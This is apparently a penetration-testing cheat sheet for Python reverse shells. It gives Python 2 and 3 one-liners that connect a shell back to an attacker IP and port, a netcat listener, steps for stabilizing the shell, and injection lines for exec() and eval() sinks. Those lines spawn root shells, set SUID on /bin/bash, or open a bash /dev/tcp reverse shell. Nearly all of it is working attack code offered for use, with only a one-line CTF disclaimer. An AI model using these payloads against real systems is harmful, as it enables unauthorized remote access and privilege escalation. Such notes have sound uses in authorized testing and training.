# Python Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

Keep both versions. Old boxes still ship Python 2 with no `python3` binary.

## Usage
Fill in your local IP (tun0 on HTB/THM) and port, then run the matching one-liner on the target.

Python 3 (spawns a pty, so it arrives half-stabilized):

```python
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("IP",PORT));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
```

Python 2:

```python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("IP",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

## Stabilization
The Python 3 payload already spawned a bash pty, so start at step 2. For the Python 2 payload, run step 1 first.

1. Spawn a pty on the target. Use whichever Python the box has.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.

## Injection variant (privilege escalation)

When a `.py` file runs as a more privileged user, through a cron job or a sudo rule, drop one of these single lines into it. A local shell inherits the runner's privileges, but only when you can trigger the file with a terminal attached. For a cron job or service with no terminal, set SUID on bash or fire a reverse shell, since a bare local shell has nowhere to land.

Local shell for an `exec()` sink:

```python
exec("import os;os.system('/bin/bash')")
```

Local shell for an `eval()` sink, as a single expression:

```python
__import__('os').system('/bin/bash')
```

No terminal, set SUID then run `/bin/bash -p` afterwards:

```python
__import__('os').system('chmod +s /bin/bash')
```

Reverse shell when the context has no terminal:

```python
__import__('os').system('bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"')
```
